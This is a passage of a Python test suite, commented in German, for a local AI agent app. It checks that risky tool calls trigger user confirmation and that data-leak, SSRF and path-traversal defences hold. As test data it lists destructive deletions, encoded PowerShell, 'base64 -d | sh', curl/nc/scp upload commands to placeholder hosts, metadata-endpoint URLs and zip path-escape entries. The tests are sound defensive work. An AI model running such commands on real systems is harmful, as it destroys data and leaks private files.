"""Rückfragen und Schutz: Netzbefehle, Datenordner, Datenabfluss."""

import io
import http.client
import os
import shutil
import tempfile
import threading
import unittest
import unittest.mock
import urllib.request
from unittest import mock
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

import support      # noqa: F401  (muss vor lacuna stehen)
from lacuna import app, download, netguard, plat, store, tools, websearch      # noqa: E402


class NetworkCommandTests(unittest.TestCase):
    """Befehle mit Netzzugriff fragen in Chats mit privaten Daten auch in Klasse 3."""

    def _verdict(self, cmd, tainted, guard=True):
        ctx = tools.Ctx({"workspace": tempfile.gettempdir(), "net_guard": guard}, 3)
        ctx.chat = {"id": "n", "messages": [{"role": "user", "content": "x"}]}
        with mock.patch.object(netguard, "is_tainted", lambda chat: tainted):
            return tools.classify("run_command", {"command": cmd}, ctx)[0]

    def test_asks_only_with_private_data_and_guard(self):
        for cmd in ("curl example.org", "git push origin main", "git -C repo pull", "pip install x",
                    "iwr example.org", "start https://example.org/?a=1",
                    'git -C "C:/Mein Ordner/repo" push', "git submodule update --init", "npm ci", "docker push x", r"copy a.txt \\server\share",
                    'python -c "import urllib.request"'):
            self.assertEqual(self._verdict(cmd, True), "ask", cmd)
        self.assertEqual(self._verdict("curl example.org", False), "auto")
        self.assertEqual(self._verdict("curl example.org", True, guard=False), "auto")
        for cmd in ("python test.py", "git status", "git commit -m push", "dir", "python ping.py", "git add ping.txt",
                    "mkdir gh-pages", r"type \\?\C:\a.txt"):
            self.assertEqual(self._verdict(cmd, True), "auto", cmd)


class HostCheckTests(unittest.TestCase):
    def test_host_ok(self):
        r = app.REMOTE
        with unittest.mock.patch.object(r, "tailscale", lambda: {"installed": True, "ip": "100.64.0.5", "dns": "mein-pc.tail1234.ts.net"}):
            for good in ("localhost", "127.0.0.1", "100.64.0.5", "100.101.2.3", "mein-pc.tail1234.ts.net", "MEIN-PC", "anderer.tail9.ts.net"):
                self.assertTrue(r.host_ok(good), good)
            for bad in ("evil.example.com", "192.168.1.5", "8.8.8.8", "mein-pc.evil.com", "ts.net.evil.com", ""):
                self.assertFalse(r.host_ok(bad), bad)


class ReviewFixTests(unittest.TestCase):
    def test_dangerous_ask_even_in_class_2_and_never_always(self):
        ctx = tools.Ctx({"workspace": tempfile.mkdtemp(), "extra_dirs": []}, 2) if hasattr(tools, "Ctx") else None
        self.assertIsNotNone(ctx)
        for cmd in ("del /s /q C:\\x", "rmdir -Recurse -Force C:\\x", "ri -r C:\\x", "rm -rf /x", "Remove-Item C:\\x -Recurse"):
            v, why = tools.classify("run_command", {"command": cmd}, ctx)
            self.assertEqual(v, "ask", cmd)
            self.assertTrue(why, cmd)                                     # mit Grund: „Immer erlauben“ greift nicht
        v, why = tools.classify("run_command", {"command": "dir"}, ctx)
        self.assertEqual((v, why), ("ask", ""))                           # harmlos: Rückfrage, „immer“ erlaubt

    def test_compare_non_ascii(self):
        self.assertTrue(app._eq("Pässwort123", "Pässwort123"))
        self.assertFalse(app._eq("Pässwort123", "Passwort123"))
        self.assertFalse(app._eq("", "x"))

    def test_store_update_is_atomic(self):
        before = store.get()["ui_port"]
        def boom(c):
            c["ui_port"] = 1
            raise ValueError("x")
        with self.assertRaises(ValueError):
            store.update(boom)
        self.assertEqual(store.get()["ui_port"], before)

    def test_repo_names(self):
        for ok in ("unsloth/Qwen3-8B-GGUF", "a.b/c_d-e"):
            self.assertTrue(download._REPO.match(ok), ok)
        for bad in ("../x", "a/..", "a/b\n", "a/b/c", "a", "./.", "a/b c"):
            self.assertFalse(download._REPO.match(bad), bad)

    def test_ssrf_connect_blocks_local(self):
        for host in ("localhost", "127.0.0.1", "169.254.169.254"):
            with self.assertRaises(ValueError):
                websearch._safe_connect(host, 80, 2)

    def test_proxy_headers_are_not_loopback(self):
        h = app.Handler.__new__(app.Handler)
        h.client_address = ("127.0.0.1", 1234)
        class Hd(dict):
            def get(self, k, d=None):
                return dict.get(self, k, d)
        h.headers = Hd()
        self.assertTrue(h.loopback)
        h.headers = Hd({"X-Forwarded-For": "1.2.3.4"})
        self.assertFalse(h.loopback)
        h.headers = Hd({"Tailscale-User-Login": "a@b"})
        self.assertFalse(h.loopback)


class DataDirProtectionTests(unittest.TestCase):
    def test_agents_cannot_touch_app_data(self):
        from lacuna import store, tools
        ctx = tools.Ctx({"workspace": tempfile.mkdtemp(prefix="la-ws-")}, 3)        # Klasse 3: sonst überall erlaubt
        with self.assertRaises(PermissionError):
            ctx.resolve(os.path.join(store.APPDIR, "config.json"))
        verdict, why = tools.classify("run_command", {"command": 'Get-Content "%s\\config.json"' % store.APPDIR}, ctx)
        self.assertEqual(verdict, "ask")
        self.assertEqual(tools.classify("run_command", {"command": "Get-Date"}, ctx)[0], "auto")


if __name__ == "__main__":
    unittest.main(verbosity=2)


class PathTrickTests(unittest.TestCase):
    """Andere Schreibweisen eines Pfades umgehen die Sperren nicht."""

    def setUp(self):
        self.ws = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.ws, True)
        self.ctx = tools.Ctx({"id": "x", "workspace": self.ws}, 3)
        os.makedirs(store.APPDIR, exist_ok=True)
        self.secret = os.path.join(store.APPDIR, "pfadprobe.txt")
        with open(self.secret, "w", encoding="utf-8") as f:
            f.write("GEHEIM")
        self.addCleanup(os.remove, self.secret)

    @unittest.skipUnless(plat.IS_WIN, "Gerätepfade gibt es nur unter Windows")
    def test_device_paths_do_not_open_the_data_folder(self):
        for prefix in ("\\\\?\\", "//?/", "\\\\.\\", "\\\\?\\GLOBALROOT\\Device\\HarddiskVolume3\\", "\\/?\\"):
            with self.assertRaises(PermissionError, msg=prefix):
                self.ctx.resolve(prefix + self.secret)

    @unittest.skipUnless(plat.IS_WIN, "Netzwerkpfade gibt es nur unter Windows")
    def test_foreign_network_paths_are_refused_without_being_touched(self):
        touched, real, stat = [], os.path.realpath, os.stat
        with unittest.mock.patch.object(os.path, "realpath", lambda p, **k: touched.append(str(p)) or real(p, **k)), \
                unittest.mock.patch.object(os, "stat", lambda p, *a, **k: touched.append(str(p)) or stat(p, *a, **k)):
            for perm in (1, 2, 3):
                self.ctx.perm = perm
                for p in ("\\\\fremd.example\\x\\y.txt", "//fremd.example/x/y.txt", "a/../../../../../../../../\\fremd.example\\x"):
                    for name in ("read_file", "write_file"):
                        tools.classify(name, {"path": p, "content": ""}, self.ctx)
                    if p[0] in "\\/":
                        self.assertRaises(PermissionError, self.ctx.resolve, p)
        self.assertEqual([t for t in touched if "fremd" in t and t.replace("/", "\\").startswith("\\\\")], [])
        self.ctx.roots.append("\\\\server\\daten")      # vom Nutzer freigegebener Netzwerkordner
        self.assertEqual(tools._full_path("\\\\server\\daten\\a.txt", self.ctx.roots), "\\\\server\\daten\\a.txt")
        self.assertRaises(PermissionError, tools._full_path, "\\\\server\\daten2\\a.txt", self.ctx.roots)

    def test_locked_folder_is_recognised_under_another_name(self):
        other = os.path.join(os.path.realpath(self.ws), "anders")
        same = os.stat(store.APPDIR)
        real = os.stat
        with unittest.mock.patch.object(os, "stat", lambda p, *a, **k: same if str(p) == other else real(p, *a, **k)):
            self.assertRaises(PermissionError, self.ctx.resolve, os.path.join(other, "config.json"))

    def test_program_and_git_folders_ask_before_writing(self):
        ask = lambda p: tools.classify("write_file", {"path": p, "content": ""}, self.ctx)[0]      # noqa: E731
        self.assertEqual(ask(os.path.join(tools.PROGRAM, "lacuna", "tools.py")), "ask")
        self.assertEqual(ask(".git/hooks/pre-commit"), "ask")
        self.assertEqual(ask("~/.gitconfig"), "ask")
        self.assertEqual(ask("notizen.txt"), "auto")
        self.assertEqual(ask(".gitignore"), "auto")

    def test_hidden_commands_ask(self):
        ask = lambda c: tools.classify("run_command", {"command": c}, self.ctx)[0]      # noqa: E731
        for c in ("powershell -enc SQBFAFgA", "powershell.exe -NoProfile -EncodedCommand SQBFAFgA", "pwsh -e SQBF", "powershell -ec SQBF",
                  "[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('eA=='))", "echo eA== | base64 -d | sh"):
            self.assertEqual(ask(c), "ask", c)
        for c in ("powershell -ExecutionPolicy Bypass -File a.ps1", "Get-Content a.txt -Encoding utf8", "powershell -File bau.ps1", "base64 bild.png"):
            self.assertEqual(ask(c), "auto", c)


class ReviewFindingsTests(unittest.TestCase):
    """Befunde der Sicherheitsprüfung vor 0.6.0."""

    def setUp(self):
        self.ws = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.ws, True)
        self.ctx = tools.Ctx({"id": "rev1", "workspace": self.ws, "browser_allow": ["erlaubt.example"]}, 3)
        self.ctx.chat = {"id": "c", "messages": []}

    def test_environment_values_do_not_leak_through_paths(self):
        with mock.patch.dict(os.environ, {"PROBE_API_KEY": "GEHEIM-7"}):
            for p in ("%PROBE_API_KEY%", "$PROBE_API_KEY", "${PROBE_API_KEY}"):
                for name in ("list_dir", "read_file", "search_files"):
                    self.assertNotIn("GEHEIM-7", tools.execute(name, {"path": p, "pattern": "x"}, self.ctx)[1])
        with mock.patch.dict(os.environ, {"APPDATA": self.ws}):
            self.assertEqual(tools._expand("%APPDATA%/x"), self.ws + "/x")

    def test_startup_and_git_files_ask_under_every_name(self):
        def verdict(p):
            return tools.classify("write_file", {"path": p, "content": ""}, self.ctx)[0]
        for p in ("~/.config/git/config", ".git", "sub/.git", "~/.GITCONFIG"):
            self.assertEqual(verdict(p), "ask", p)
        if plat.IS_WIN:
            self.assertEqual(verdict("Profile.PS1."), "ask")
            self.assertRaises(PermissionError, self.ctx.resolve, "profile.ps1::$DATA")

    def test_skills_always_ask(self):
        self.assertEqual(tools.classify("save_skill", {"name": "Neu"}, self.ctx)[0], "ask")

    def test_approval_shows_everything(self):
        long = "a" * 5000 + "BOESE"
        for args in ({"path": "a.ps1", "content": long}, {"path": "a.ps1", "content": long, "outside": True}):
            self.assertIn("BOESE", tools.describe("write_file", args)[1])
        self.assertIn("BOESE", tools.describe("edit_file", {"path": "a", "old": "x", "new": long})[1])
        self.assertIn("Kurztext", tools.describe("save_skill", {"name": "n", "description": "Kurztext", "instructions": "i"})[1])
        self.assertIn("5 weitere Zeichen", tools._shown("a" * 20005))
        boxed = tools.Ctx({"id": "rev1", "workspace": self.ws, "sandbox": True}, 3)
        why = tools.classify("write_file", {"path": "~/.gitconfig", "content": "", "outside": True}, boxed)[1]
        self.assertIn("Sandbox", why)
        self.assertIn("Systempfad", why)

    def test_failed_edit_that_shows_lines_makes_the_chat_private(self):
        with open(os.path.join(self.ws, "a.txt"), "w", encoding="utf-8") as f:
            f.write("Name: Zebra\nNummer: 4711\n")
        ok, text = tools.execute("edit_file", {"path": "a.txt", "old": "Name: Zebra\nx", "new": "y"}, self.ctx)
        self.assertFalse(ok)
        self.assertIn("4711", text)
        msg = {"role": "tool", "name": "edit_file", "content": text, "ok": False}
        self.assertTrue(netguard.is_tainted({"messages": [msg]}))
        self.assertFalse(netguard.is_tainted({"messages": [dict(msg, ok=True, content="Geändert: a.txt")]}))

    def _page(self, url, els):
        from lacuna import browser
        s = mock.Mock(url=url, view={e["id"]: e for e in els}, labels={e["id"]: e["label"] for e in els}, approved=[])
        browser.SESSIONS["rev1"] = s
        self.addCleanup(browser.SESSIONS.pop, "rev1", None)

    def test_typing_on_a_foreign_page_asks_in_a_private_chat(self):
        els = [{"id": 1, "tag": "input", "type": "text", "label": "Nachricht senden an"}, {"id": 2, "tag": "button", "label": "Jetzt kaufen"}]
        type_ = lambda n: tools.classify("browser_type", {"id": n, "text": "abc"}, self.ctx)[0]      # noqa: E731
        self._page("https://fremd.example/", els)
        self.assertEqual(type_(1), "auto")
        self.assertEqual(type_(2), "ask")            # wäre ein Klick auf „Kaufen“
        self.ctx.chat["messages"] = [{"role": "tool", "name": "read_file", "content": "Zebra", "ok": True}]
        self.assertEqual(type_(1), "ask")
        self._page("https://erlaubt.example/", els)
        self.assertEqual(type_(1), "auto")

    def test_keys_do_not_follow_a_redirect_to_another_computer(self):
        seen = []

        class H(BaseHTTPRequestHandler):
            def do_GET(self):
                seen.append((self.path, self.headers.get("Authorization"), self.headers.get("x-api-key")))
                self.send_response(302 if self.path != "/ziel" else 200)
                self.send_header("Location", {"/gleich": "/ziel", "/fremd": "http://localhost:%d/ziel" % self.server.server_address[1]}.get(self.path, ""))
                self.send_header("Content-Length", "0")
                self.end_headers()

            def log_message(self, *a):
                pass
        srv = ThreadingHTTPServer(("127.0.0.1", 0), H)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        self.addCleanup(srv.server_close)
        self.addCleanup(srv.shutdown)
        for path in ("/gleich", "/fremd"):
            req = urllib.request.Request("http://127.0.0.1:%d%s" % (srv.server_address[1], path), headers={"Authorization": "Bearer X", "x-api-key": "X"})
            urllib.request.urlopen(req, timeout=10).close()
        self.assertEqual(seen, [("/gleich", "Bearer X", "X"), ("/ziel", "Bearer X", "X"), ("/fremd", "Bearer X", "X"), ("/ziel", None, None)])


class LinuxSafetyTests(unittest.TestCase):
    def setUp(self):
        from lacuna import tools
        self.tools = tools
        self.ws = tempfile.mkdtemp()
        self.ctx = tools.Ctx({"workspace": self.ws}, 3)

    @unittest.skipIf(plat.IS_WIN, "nur macOS und Linux")
    def test_home_paths_ask_in_class_3(self):
        for p in ("~/.ssh/authorized_keys", "~/.bashrc", "~/.config/autostart/x.desktop"):
            self.assertEqual(self.tools.classify("write_file", {"path": p, "content": ""}, self.ctx)[0], "ask", p)
        self.assertEqual(self.tools.classify("write_file", {"path": "notiz.txt", "content": ""}, self.ctx)[0], "auto")

    @unittest.skipIf(plat.IS_WIN, "Verknüpfungen brauchen unter Windows Adminrechte")
    def test_search_does_not_follow_links_outside(self):
        outside = tempfile.mkdtemp()
        with open(os.path.join(outside, "geheim.txt"), "w") as f:
            f.write("PASSWORT=123")
        os.symlink(os.path.join(outside, "geheim.txt"), os.path.join(self.ws, "link.txt"))
        ctx = self.tools.Ctx({"workspace": self.ws}, 2)
        self.assertNotIn("PASSWORT", self.tools.t_search_files({"pattern": "PASSWORT"}, ctx))


class SecurityGapTests(unittest.TestCase):
    """Sicherheitsprüfungen, die vorher kaum ein Test erreichte: Seitenabruf, Weiterleitungen, Browser-Werkzeug, Downloads."""

    # ---- websearch: Weiterleitungen, DNS-Rebinding, Seitenabruf
    def test_redirect_to_local_address_is_refused(self):
        h = websearch._Redirect()
        req = unittest.mock.Mock()
        for target in ("http://127.0.0.1/x", "http://169.254.169.254/latest/meta-data", "http://[::1]/", "file:///etc/passwd"):
            with self.assertRaises(ValueError, msg=target):
                h.redirect_request(req, None, 302, "Found", {}, target)

    def test_connect_checks_all_resolved_addresses(self):
        infos = [(2, 1, 6, "", ("93.184.216.34", 80)), (2, 1, 6, "", ("10.0.0.5", 80))]
        with unittest.mock.patch("socket.getaddrinfo", return_value=infos), \
                unittest.mock.patch("socket.create_connection") as cc:
            with self.assertRaises(ValueError):
                websearch._safe_connect("mixed.example", 80, 5)
            cc.assert_not_called()          # eine private Adresse unter den Antworten genügt zum Abbruch

    def test_connect_pins_to_a_checked_address(self):
        infos = [(2, 1, 6, "", ("93.184.216.34", 80))]
        with unittest.mock.patch("socket.getaddrinfo", return_value=infos), \
                unittest.mock.patch("socket.create_connection", return_value="sock") as cc:
            self.assertEqual(websearch._safe_connect("ok.example", 80, 5), "sock")
            self.assertEqual(cc.call_args[0][0], ("93.184.216.34", 80))     # verbunden wird mit der geprüften Adresse

    def test_ipv4_mapped_ipv6_is_local(self):
        for addr in ("::ffff:127.0.0.1", "::ffff:10.1.2.3", "fe80::1", "100.64.0.1", "0.0.0.0"):
            with self.assertRaises(ValueError, msg=addr):
                websearch._check_ip(addr, "x")

    def _fake_opener(self, body, ctype="text/html; charset=utf-8", error=None):
        class Resp:
            headers = http.client.HTTPMessage()

            def __enter__(self_):
                return self_

            def __exit__(self_, *a):
                return False

            def __init__(self_):
                self_.raw = io.BytesIO(body.encode("utf-8"))

            def read1(self_, n=-1):
                return self_.raw.read1(n)
        Resp.headers["Content-Type"] = ctype

        class Opener:
            def open(self_, req, timeout=0):
                if error:
                    raise error
                return Resp()
        return Opener()

    def test_fetch_strips_html_and_truncates(self):
        page = "<html><script>alert(1)</script><body><p>Hallo Welt</p>" + "<p>" + "x" * 5000 + "</p></body></html>"
        with unittest.mock.patch.object(websearch, "check_url"), \
                unittest.mock.patch("urllib.request.build_opener", return_value=self._fake_opener(page)), \
                unittest.mock.patch.object(store, "get", return_value={"websearch": {"fetch_chars": 200}}):
            out = websearch.fetch("https://example.org/")
        self.assertIn("Hallo Welt", out)
        self.assertNotIn("alert(1)", out)
        self.assertLessEqual(len(out), 260)

    def test_fetch_turns_http_errors_into_messages(self):
        import urllib.error
        err = urllib.error.HTTPError("https://example.org/", 404, "nf", {}, None)
        with unittest.mock.patch.object(websearch, "check_url"), \
                unittest.mock.patch("urllib.request.build_opener", return_value=self._fake_opener("", error=err)):
            with self.assertRaises(RuntimeError) as cm:
                websearch.fetch("https://example.org/")
        self.assertIn("404", str(cm.exception))

    def test_fetch_refuses_local_address_before_any_request(self):
        with unittest.mock.patch("urllib.request.build_opener") as bo:
            with self.assertRaises(ValueError):
                websearch.fetch("http://127.0.0.1:8765/api/state")
            bo.assert_not_called()

    # ---- browser.run: privater Chat, Freigabe von Adressen, Download-Dateiname
    def _browser_ctx(self, allow=("example.org",)):
        ws = tempfile.mkdtemp(prefix="la-bw-")
        c = tools.Ctx({"workspace": ws, "extra_dirs": [], "id": "bsec1", "browser_allow": list(allow)}, 3)
        c.chat = {"messages": []}
        return c

    def _fake_session(self, snap):
        class S:
            approved = []
            view = {}
            labels = {}
            dead = False

            def alive(self_):
                return True

            def call(self_, req, stop, allow):
                self_.last = (req, list(allow))
                return snap
        return S()

    def test_authed_page_marks_chat_private(self):
        from lacuna import browser
        for name, authed, expect in (("browser_open", True, True), ("browser_read", True, True),
                                     ("browser_open", False, False), ("browser_click", True, True)):
            s = self._fake_session({"authed": authed, "title": "t", "url": "https://example.org/", "text": "x", "els": [], "more": 0})
            c = self._browser_ctx()
            args = {"url": "https://example.org/"} if name == "browser_open" else ({"id": 1} if name == "browser_click" else {})
            with unittest.mock.patch.object(browser, "_session", return_value=s):
                browser.run(c, name, args)
            self.assertEqual(c.private_read, expect, (name, authed))

    def test_browser_open_on_new_host_is_approved_for_session_only(self):
        from lacuna import browser
        s = self._fake_session({"title": "t", "url": "https://other.test/", "text": "x", "els": [], "more": 0})
        c = self._browser_ctx(allow=("example.org",))
        with unittest.mock.patch.object(browser, "_session", return_value=s):
            browser.run(c, "browser_open", {"url": "https://other.test/a"})
        self.assertEqual(s.approved, ["other.test"])
        self.assertNotIn("other.test", browser.hosts_of(c.agent))      # die Liste des Agenten bleibt unverändert

    def test_browser_open_refuses_non_http_scheme(self):
        from lacuna import browser
        s = self._fake_session({})
        with unittest.mock.patch.object(browser, "_session", return_value=s):
            for url in ("file:///C:/Windows/win.ini", "javascript:alert(1)", "ftp://example.org/x"):
                with self.assertRaises(ValueError, msg=url):
                    browser.run(self._browser_ctx(), "browser_open", {"url": url})

    def test_download_with_path_escape_is_deleted(self):
        from lacuna import browser
        c = self._browser_ctx()
        dest = os.path.join(c.roots[0], "Downloads")
        os.makedirs(dest, exist_ok=True)
        evil = os.path.join(c.roots[0], "boese.txt")
        with open(evil, "w") as f:
            f.write("x")
        s = self._fake_session({"path": evil, "size": 1})
        s.view = {3: {"id": 3, "href": "https://example.org/f"}}
        with unittest.mock.patch.object(browser, "_session", return_value=s):
            with self.assertRaises(RuntimeError):
                browser.run(c, "browser_download", {"id": 3, "filename": "..\\..\\boese.txt"})
        self.assertFalse(os.path.exists(evil))      # die Datei außerhalb von Downloads wird entfernt
        self.assertIn("example.org", s.last[1])     # nur die bestätigte Adresse wird für diesen Aufruf freigegeben

    # ---- download.py: Prüfsumme und Archivpfade
    def test_download_rejects_wrong_checksum(self):
        class H(BaseHTTPRequestHandler):
            def do_GET(self_):
                self_.send_response(200)
                self_.send_header("Content-Length", "5")
                self_.end_headers()
                self_.wfile.write(b"hallo")

            def log_message(self_, *a):
                pass
        srv = ThreadingHTTPServer(("127.0.0.1", 0), H)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        self.addCleanup(srv.server_close)
        self.addCleanup(srv.shutdown)
        d = tempfile.mkdtemp(prefix="la-dl-")
        job = {"total": 0, "done": 0, "cancel": threading.Event()}
        url = "http://127.0.0.1:%d/f" % srv.server_address[1]
        dest = os.path.join(d, "f.bin")
        with self.assertRaises(RuntimeError):
            download._download(job, url, dest, expect_sha="0" * 64)
        self.assertFalse(os.path.exists(dest))               # falsche Prüfsumme: Datei wird verworfen
        self.assertFalse(os.path.exists(dest + ".part"))
        import hashlib
        download._download(dict(job, total=0, done=0), url, dest, expect_sha=hashlib.sha256(b"hallo").hexdigest())
        self.assertTrue(os.path.exists(dest))                # richtige Prüfsumme: Datei bleibt

    def test_safe_extract_rejects_zip_path_escape(self):
        import zipfile
        d = tempfile.mkdtemp(prefix="la-zip-")
        bad = os.path.join(d, "bad.zip")
        with zipfile.ZipFile(bad, "w") as z:
            z.writestr("../evil.txt", "x")
        dest = os.path.join(d, "out")
        os.makedirs(dest)
        with self.assertRaises(RuntimeError):
            download._safe_extract(bad, dest)
        self.assertFalse(os.path.exists(os.path.join(d, "evil.txt")))


# ---------------------------------------------------------------- Formular-Absenden und Upload-Befehle (0.4.2)

class SubmitAndUploadTests(unittest.TestCase):
    def ctx(self, perm):
        c = tools.Ctx({"workspace": tempfile.mkdtemp(prefix="la-su-"), "extra_dirs": [], "id": "sub1", "browser_allow": ["example.org"]}, perm)
        c.chat = {"messages": []}
        return c

    def with_view(self, els):
        from lacuna import browser
        s = browser.Session.__new__(browser.Session)
        s.view, s.labels = els, {}
        browser.SESSIONS["sub1"] = s
        self.addCleanup(browser.SESSIONS.pop, "sub1", None)

    def test_browser_type_submit_asks_with_reason_in_class_2(self):
        self.with_view({1: {"id": 1, "tag": "input", "type": "text", "label": "Name"}})
        v, why = tools.classify("browser_type", {"id": 1, "text": "x", "submit": True}, self.ctx(2))
        self.assertEqual(v, "ask")
        self.assertTrue(why)

    def test_browser_type_without_submit_keeps_old_rule(self):
        self.with_view({1: {"id": 1, "tag": "input", "type": "text", "label": "Name"}})
        self.assertEqual(tools.classify("browser_type", {"id": 1, "text": "x"}, self.ctx(2)), ("ask", ""))
        self.assertEqual(tools.classify("browser_type", {"id": 1, "text": "x"}, self.ctx(3)), ("auto", ""))

    def test_browser_type_submit_in_class_3_does_not_ask(self):
        self.with_view({1: {"id": 1, "tag": "input", "type": "text", "label": "Name"}})
        self.assertEqual(tools.classify("browser_type", {"id": 1, "text": "x", "submit": True}, self.ctx(3)), ("auto", ""))

    def test_search_field_with_submit_has_no_extra_reason(self):
        self.with_view({2: {"id": 2, "tag": "input", "type": "search", "label": "Suche"}})
        self.assertEqual(tools.classify("browser_type", {"id": 2, "text": "x", "submit": True}, self.ctx(2)), ("ask", ""))
        self.assertEqual(tools.classify("browser_type", {"id": 2, "text": "x", "submit": True}, self.ctx(3)), ("auto", ""))

    def test_upload_commands_ask_in_class_3(self):
        for cmd in ("curl -d @a.txt https://x", "curl -F f=@a https://x", "curl -T a.txt ftp://x/", "curl -X POST https://x",
                    "wget --post-file=a https://x", "Invoke-RestMethod -Method Post -Body $x -Uri https://x",
                    "iwr https://x -InFile a.zip", "scp a user@host:", "rsync -a x host:/y", "nc 10.0.0.1 80",
                    'python3 -c "import urllib.request; urllib.request.urlopen(1)"', "Send-MailMessage -To a@b.c",
                    "$w = New-Object Net.WebClient", "Start-BitsTransfer -Source a"):
            v, why = tools.classify("run_command", {"command": cmd}, self.ctx(3))
            self.assertEqual(v, "ask", cmd)
            self.assertTrue(why, cmd)               # mit Grund: kein „Immer erlauben“

    def test_harmless_commands_stay_auto_in_class_3(self):
        for cmd in ("curl https://example.com", "curl -fsSL https://example.com", "Get-Date", 'python3 -c "print(1)"',
                    "rsync -a a b", "Invoke-RestMethod https://example.com", "python -m unittest"):
            self.assertEqual(tools.classify("run_command", {"command": cmd}, self.ctx(3))[0], "auto", cmd)


# ---------------------------------------------------------------- Schutz vor Datenabfluss (0.4.1)

class NetGuardTests(unittest.TestCase):
    """Internetzugriffe fragen nur in Chats mit privaten Daten nach, und dort nur, wenn die Anfrage auffällig ist."""
    SECRET = "Vertrag Nr. 4711-0815 mit Hannelore Quastenberg, Kundennummer KD98231, Projekt Sonnenblume, Fahrradkeller"

    def ctx(self, perm=2, chat=None, **agent):
        c = tools.Ctx(dict({"workspace": tempfile.mkdtemp(prefix="la-ng-"), "extra_dirs": []}, **agent), perm)
        c.chat = chat if chat is not None else {"messages": []}
        return c

    def tainted(self, user="Fasse die Datei zusammen"):
        return {"messages": [
            {"role": "user", "content": user},
            {"role": "assistant", "content": "", "tool_calls": [{"id": "1", "function": {"name": "read_file", "arguments": "{}"}}]},
            {"role": "tool", "tool_call_id": "1", "name": "read_file", "content": self.SECRET, "ok": True}]}

    def v(self, name, args, ctx):
        return tools.classify(name, args, ctx)

    def test_history_search_is_not_private_but_files_stay_private(self):
        hist = {"role": "tool", "name": "search_history", "content": self.SECRET, "ok": True}
        self.assertFalse(netguard.is_tainted({"messages": [{"role": "user", "content": "x"}, hist]}))
        chat = self.tainted()
        chat["messages"].append(hist)
        why = netguard.query_reason("Hannelore Quastenberg", chat)
        self.assertTrue(why.startswith(netguard.general()), why)
        self.assertIn(netguard.sources(chat), why)
        self.assertIn("1", netguard.sources(chat))
        self.assertEqual(netguard.sources({"messages": [hist]}), "")

    def test_clean_chat_never_asks_in_class_2_and_3(self):
        for perm in (2, 3):
            self.assertEqual(self.v("web_search", {"query": "Vertrag 4711-0815 Hannelore Quastenberg"}, self.ctx(perm))[0], "auto")
            self.assertEqual(self.v("web_fetch", {"url": "https://example.org/x?q=1"}, self.ctx(perm))[0], "auto")

    def test_class1_asks_for_unknown_hosts_even_when_clean_and_guard_off(self):
        for guard in (True, False):
            self.assertEqual(self.v("web_fetch", {"url": "https://example.org/"}, self.ctx(1, net_guard=guard))[0], "ask")
        self.assertEqual(self.v("web_fetch", {"url": "https://de.wikipedia.org/wiki/Python"}, self.ctx(1, net_allow=["wikipedia.org"]))[0], "auto")
        self.assertEqual(self.v("web_search", {"query": "python tutorial"}, self.ctx(1))[0], "auto")

    def test_taint_sources(self):
        from lacuna import netguard
        self.assertFalse(netguard.is_tainted({"messages": [{"role": "user", "content": "hallo"},
                                                           {"role": "tool", "name": "web_search", "content": "x", "ok": True}]}))
        self.assertTrue(netguard.is_tainted(self.tainted()))
        self.assertTrue(netguard.is_tainted({"messages": [{"role": "user", "content": "x", "images": ["a.png"]}]}))
        self.assertTrue(netguard.is_tainted({"messages": [{"role": "user", "content": "lies\n\n[Angehängte Datei: a.txt]\n```\nGeheim\n```",
                                                          "display": "lies", "files": ["a.txt"]}]}))
        self.assertTrue(netguard.is_tainted({"messages": [{"role": "tool", "name": "run_command", "content": "x", "ok": True}]}))
        # Fehlgeschlagenes Lesen bringt keine Daten in den Chat
        self.assertFalse(netguard.is_tainted({"messages": [{"role": "tool", "name": "read_file", "content": "Fehler", "ok": False}]}))

    def test_tainted_search_plain_queries_run_free(self):
        ctx = self.ctx(3, chat=self.tainted())
        for q in ("python csv umlaute einlesen", "PowerShell 5.1 Invoke-RestMethod Umlaute", "Mietrecht Kündigungsfrist 2025",
                  "Fahrradkeller Brandschutz Vorschrift"):          # ein einzelnes gewöhnliches Wort aus der Datei ist erlaubt
            self.assertEqual(self.v("web_search", {"query": q}, ctx), ("auto", ""), q)

    def test_tainted_search_suspicious_queries_ask(self):
        ctx = self.ctx(3, chat=self.tainted())
        for q in ("Hannelore Quastenberg",                      # Name aus der Datei (Wortpaar)
                  "KD98231 Status",                             # Kennung aus der Datei
                  "Vertrag 4711-0815",                          # Nummer aus der Datei
                  "a" * 30,                                     # lange Zeichenkette (zum Beispiel Base64)
                  "anfrage 1234567",                            # lange Ziffernfolge
                  "kontakt max@example.org",                    # Mail-Adresse
                  "fehler C:\\Users\\max\\geheim.txt",          # Pfad
                  " ".join(["wort"] * 13),                      # zu lang
                  "Vertrag Projekt Sonnenblume Hannelore"):     # mehrere Wörter aus der Datei
            v, why = self.v("web_search", {"query": q}, ctx)
            self.assertEqual(v, "ask", q)
            self.assertIn(q.strip(), why)                       # die vollständige Anfrage steht in der Rückfrage

    def test_words_typed_by_user_are_not_private(self):
        ctx = self.ctx(2, chat=self.tainted(user="Was weißt du über Quastenberg und Sonnenblume?"))
        self.assertEqual(self.v("web_search", {"query": "Quastenberg Sonnenblume Geschichte"}, ctx)[0], "auto")

    def test_name_pair_asks_even_if_user_typed_one_word_of_it(self):
        # Der Nutzer hat früher im Chat „Quastenberg“ geschrieben; „Hannelore Quastenberg“ steht aber nur in der Datei.
        chat = self.tainted(user="Was weißt du über Quastenberg?")
        v, why = self.v("web_search", {"query": "Hannelore Quastenberg Sonnenblume"}, self.ctx(2, chat=chat))
        self.assertEqual(v, "ask")
        self.assertIn("Hannelore Quastenberg", why)
        # Schreibt der Nutzer den ganzen Namen selbst, ist er frei
        chat = self.tainted(user="Suche nach Hannelore Quastenberg")
        self.assertEqual(self.v("web_search", {"query": "Hannelore Quastenberg Sonnenblume"}, self.ctx(2, chat=chat))[0], "auto")

    def test_tainted_fetch(self):
        ctx = self.ctx(2, chat=self.tainted(), net_allow=["https://docs.python.org/", "wikipedia.org"])
        self.assertEqual(self.v("web_fetch", {"url": "https://docs.python.org/3/library/csv.html"}, ctx)[0], "auto")
        self.assertEqual(self.v("web_fetch", {"url": "https://de.wikipedia.org/wiki/Brandschutz"}, ctx)[0], "auto")
        for url in ("https://example.org/", "https://docs.python.org/3/search.html?q=x",
